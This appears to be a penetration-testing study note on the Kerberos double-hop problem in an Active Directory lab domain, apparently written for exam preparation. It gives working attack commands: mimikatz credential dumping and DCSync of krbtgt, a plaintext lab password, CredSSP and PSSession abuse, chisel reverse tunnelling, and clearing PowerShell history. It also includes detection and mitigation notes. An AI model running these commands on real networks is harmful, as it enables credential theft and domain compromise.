# Kerberos "Double Hop" Problem — Lateral Movement & Authentication Workarounds
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ AD_HUB]]

> [!TLDR]
> **WHEN:** Attempting to authenticate across two or more network hops (e.g., Attack Host → Target A → Target B) using Kerberos/WinRM, where credentials are not cached on the intermediate host.
>
> **FLOW:** IDENTIFY HOP LIMITATION → CHOOSE WORKAROUND (PSCredential / PSSession Config / CredSSP) → EXECUTE COMMANDS → VERIFY TGT → CLEANUP
>
> **PRIMARY CHECKS:** `klist` → `mimikatz sekurlsa::logonpasswords` → `Get-PSSessionConfiguration`
>
> **GOAL:** Successfully execute domain enumeration or lateral movement commands (e.g., PowerView, SharpHound) from a remote session without encountering "An operations error occurred" due to missing Ticket-Granting Tickets (TGTs).

---

## 🎯 OBJECTIVE

Overcome the Kerberos Double Hop limitation during Active Directory lateral movement. By leveraging credential passing techniques, session configurations, or delegation abuse, operators can ensure seamless multi-hop authentication for domain enumeration and exploitation, bypassing the default Kerberos restriction that prevents credential forwarding.

---

# 🔎 01 — DISCOVERY

## Automated

```powershell
# Check cached Kerberos tickets in current session
klist

# Dump credentials to verify if plaintext/hash is cached (Requires Admin/Debug)
.\mimikatz.exe "privilege::debug" "sekurlsa::logonpasswords" exit
```

## Manual

### The Core Problem Explained
When connecting via WinRM/PowerShell remoting:
1. **TGS ticket sent:** Allows access to the immediate target (Host A).
2. **TGT ticket NOT sent:** Cannot request new TGS tickets for additional resources (Host B).
3. **No credential caching:** Password/hash is not stored in remote session memory.
4. **Authentication failure:** Subsequent resource access (e.g., querying the Domain Controller) is denied.

> [!CHECK]  
> **Kerberos vs. NTLM in Multi-Hop:**
> - **Kerberos:** Tickets are resource-specific and non-transferable. Without explicit delegation, the TGT is never forwarded to Host A.
> - **NTLM:** Hash-based and session-persistent. The hash is stored in memory and can be reused for subsequent authentication attempts across multiple hops.
> 
> **Symptom:** Running `Get-DomainUser -SPN` from a WinRM session fails with:  
> `Exception calling "FindAll" with "0" argument(s): "An operations error occurred."`

---

# 🧭 02 — DECISION TREE

```text
                     WINRM / PS REMOTING SESSION ESTABLISHED
                          │
                          ▼
                 Need to access a third resource 
                 (e.g., query Domain Controller)?
                          │
                          ▼
                 Check for Unconstrained Delegation 
                 on Target Host A?
                    │           │
                   YES          NO
                    │           │
                    ▼           ▼
              TGT is forwarded   Choose Workaround based 
              automatically.     on your access level:
                    │                 │
                    │        ┌────────┴────────┐
                    │        ▼                 ▼
                    │   CLI / Evil-WinRM   GUI / Local Admin
                    │        │                 │
                    │        ▼                 ▼
                    │   PSCredential      Register PSSession
                    │   Object Method     Configuration
                    │        │                 │
                    └────────┴────────┬────────┘
                                      ▼
                                 Alternative: 
                                 CredSSP / Port Forwarding
                                      │
                                      ▼
                                 Verify TGT (klist) & Execute
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — PSCredential Object Method

> [!WHEN]  
> You are operating from a Linux attack host via Evil-WinRM, or in a non-interactive CLI session where GUI access is unavailable.

### CHECK
```powershell
# Verify current session lacks TGT
klist
# Output shows only HTTP/DEV01 ticket, NO krbtgt ticket.
```

### EXPLOIT
```powershell
# 1. Convert plaintext password to SecureString
$SecPassword = ConvertTo-SecureString '!qazXSW@' -AsPlainText -Force

# 2. Create PSCredential object
$Cred = New-Object System.Management.Automation.PSCredential('INLANEFREIGHT\backupadm', $SecPassword)

# 3. Import tool and execute commands WITH the credential object
Import-Module .\PowerView.ps1
Get-DomainUser -SPN -Credential $Cred | Select-Object samaccountname
```

### VERIFY
```powershell
# Expected Output: List of SPN accounts (azureconnect, backupjob, krbtgt, etc.)
# Without -Credential $Cred, the same command throws "An operations error occurred."
```

---

## Attack Vector 2 — Register PSSession Configuration

> [!WHEN]  
> You have GUI access (RDP/Console) to a Windows host, possess local administrative privileges, and need a persistent solution that works with all PowerShell tools without passing `-Credential` every time.

### CHECK
```powershell
# Verify you have rights to register session configurations
Get-PSSessionConfiguration
```

### EXPLOIT
```powershell
# 1. Exit current WinRM session first
Exit-PSSession

# 2. Register new session configuration with RunAs credentials
Register-PSSessionConfiguration -Name backupadmsess -RunAsCredential INLANEFREIGHT\backupadm
# ⚠️ Warning: This bypasses the Windows security model boundary for this endpoint.

# 3. Restart WinRM service (will disconnect current sessions)
Restart-Service WinRM

# 4. Connect using the named configuration
Enter-PSSession -ComputerName DEV01 -Credential INLANEFREIGHT\backupadm -ConfigurationName backupadmsess
```

### VERIFY
```powershell
# Check cached tickets (now shows TGT!)
klist
# Output: Server: krbtgt/INLANEFREIGHT.LOCAL @ INLANEFREIGHT.LOCAL

# Execute commands natively without credential objects
Get-DomainUser -SPN | Select-Object samaccountname
```

---

## Attack Vector 3 — Alternative Methods (CredSSP & Port Forwarding)

> [!WHEN]  
> Standard workarounds fail, or you need to tunnel traffic for tools that do not support PowerShell remoting.

### EXPLOIT — CredSSP (Credential Security Support Provider)
```powershell
# 1. Enable CredSSP on client (Attack Host)
Enable-WSManCredSSP -Role Client -DelegateComputer "DEV01.INLANEFREIGHT.LOCAL"

# 2. Enable CredSSP on server (Target Host)
Enable-WSManCredSSP -Role Server

# 3. Connect using CredSSP authentication
$Cred = Get-Credential
Enter-PSSession -ComputerName "DEV01" -Credential $Cred -Authentication CredSSP
```

### EXPLOIT — Port Forwarding / Tunneling
```bash
# Forward LDAP through SSH tunnel to bypass WinRM hop limits
ssh -L 389:DC01.INLANEFREIGHT.LOCAL:389 user@jump-host

# Use SOCKS proxy for application-layer forwarding
./chisel server -p 8080 --reverse
./chisel client DEV01:8080 R:1080:socks
```

---

## Attack Vector 4 — Abusing Delegation (The Exception)

> [!WHEN]  
> The target host is explicitly configured to allow credential forwarding, negating the double hop problem entirely.

### EXPLOIT — Unconstrained Delegation
```powershell
# Identify computers with unconstrained delegation
Get-DomainComputer -Unconstrained | Select-Object name

# If DEV01 has this, your TGT is automatically forwarded and cached 
# when you authenticate to it, allowing immediate DC queries.
```

### EXPLOIT — Resource-Based Constrained Delegation (RBCD)
```powershell
# If you have GenericWrite/GenericAll over Target B, you can configure 
# Target B to trust Target A for delegation, creating a custom double-hop path.
```

---

# 🧪 04 — VERIFICATION

After applying a workaround, always verify that the authentication boundary has been successfully crossed:

```powershell
# 1. Verify TGT presence
klist | Select-String "krbtgt"

# 2. Test domain enumeration
Get-DomainComputer | Measure-Object
# Should return a count > 0, not an error.

# 3. Test privileged actions (if applicable)
.\mimikatz.exe "lsadump::dcsync /user:krbtgt" exit
```

> [!SUCCESS]  
> Expected: `klist` displays a `krbtgt/INLANEFREIGHT.LOCAL` ticket, and PowerView/SharpHound commands execute without "operations error" exceptions.

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> Workarounds like PSSession Configuration and CredSSP introduce significant security risks by caching credentials or allowing impersonation. Always revert changes post-engagement.

### Cleanup Procedures
```powershell
# 1. Unregister the custom PSSession configuration
Unregister-PSSessionConfiguration -Name backupadmsess

# 2. Restart WinRM to clear the configuration from memory
Restart-Service WinRM

# 3. Disable CredSSP if it was enabled
Disable-WSManCredSSP -Role Client
Disable-WSManCredSSP -Role Server

# 4. Clear PowerShell history
Remove-Item (Get-PSReadlineOption).HistorySavePath -ErrorAction SilentlyContinue
Clear-History
```

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
DOUBLE HOP WORKAROUND WORKFLOW
│
├── 1. IDENTIFY FAILURE
│    └── PowerView/SharpHound fails with "operations error" from WinRM
│
├── 2. ASSESS ACCESS
│    ├── CLI / Evil-WinRM → Use PSCredential Object
│    ├── GUI / Local Admin → Use Register-PSSessionConfiguration
│    └── Trusted Network → Use CredSSP (with caution)
│
├── 3. EXECUTE WORKAROUND
│    ├── Create $Cred object and append -Credential $Cred
│    └── OR Register config → Restart WinRM → Reconnect with -ConfigurationName
│
├── 4. VERIFY
│    └── klist shows krbtgt ticket → Get-DomainUser succeeds
│
└── 5. CLEANUP
     └── Unregister-PSSessionConfiguration → Restart WinRM → Clear history
```

---

# ⚡ 07 — QUICK REFERENCE

| Goal | Command / Syntax |
|---|---|
| **Check Tickets** | `klist` |
| **Check Cached Creds** | `.\mimikatz.exe "privilege::debug" "sekurlsa::logonpasswords"` |
| **Create PSCredential** | `$Cred = New-Object PSCredential('DOMAIN\user', (ConvertTo-SecureString 'pass' -AsPlainText -Force))` |
| **Use PSCredential** | `Get-DomainUser -SPN -Credential $Cred` |
| **Register Session Config** | `Register-PSSessionConfiguration -Name mysession -RunAsCredential DOMAIN\user` |
| **Connect to Config** | `Enter-PSSession -ComputerName DEV01 -ConfigurationName mysession` |
| **Unregister Config** | `Unregister-PSSessionConfiguration -Name mysession` |
| **Enable CredSSP (Client)** | `Enable-WSManCredSSP -Role Client -DelegateComputer "target"` |
| **Enable CredSSP (Server)** | `Enable-WSManCredSSP -Role Server` |
| **Find Unconstrained Delegation** | `Get-DomainComputer -Unconstrained` |

---

# 🛡️ 08 — DEFENSIVE NOTES

| Attack Vector | Detection Signature (Event IDs) | Mitigation |
|---|---|---|
| **PSSession Config Abuse** | Event ID 4103/4104 (PowerShell Script Block Logging) showing `Register-PSSessionConfiguration`. | Regularly audit PSSession configurations (`Get-PSSessionConfiguration`). Restrict who can register them. |
| **CredSSP Usage** | Event ID 4648 (Logon with explicit credentials) followed by Event ID 4624 (Type 3). | Disable CredSSP via Group Policy unless explicitly required. Monitor registry changes in `CredentialsDelegation`. |
| **Double Hop Enumeration** | Spike in LDAP/Kerberos traffic originating from a non-DC, non-admin workstation. | Implement network segmentation. Monitor for unusual service ticket requests (TGS-REQ) from intermediate hosts. |
| **Unconstrained Delegation** | Event ID 4624 with unusual logon types, or TGT forwarding in Kerberos traffic. | Audit and remove Unconstrained Delegation from all computers. Enforce Constrained Delegation or RBCD instead. |

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **The vulnerability is not "Kerberos is broken."**
> 
> The "vulnerability" is a deliberate security design: Kerberos intentionally prevents credential forwarding to protect against replay attacks. This inadvertently blocks legitimate multi-hop administrative tasks unless explicitly configured via delegation or workarounds, which attackers then exploit.

> [!TLDR]  
> **1. Identify double hop failure → 2. Select workaround based on access level (PSCredential for CLI, PSSession Config for GUI) → 3. Execute commands → 4. Verify TGT presence via `klist` → 5. Cleanup configurations.**

> [!WARNING]  
> **PSSession Configuration and CredSSP introduce massive security risks.** They explicitly cache credentials or allow impersonation, bypassing the Windows security model boundary. Never use these in untrusted environments, and **always** revert the changes (`Unregister-PSSessionConfiguration`) immediately after completing your enumeration to avoid leaving a persistent backdoor for other threat actors.

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ AD_HUB]]  ·  Manual home → [[README]]

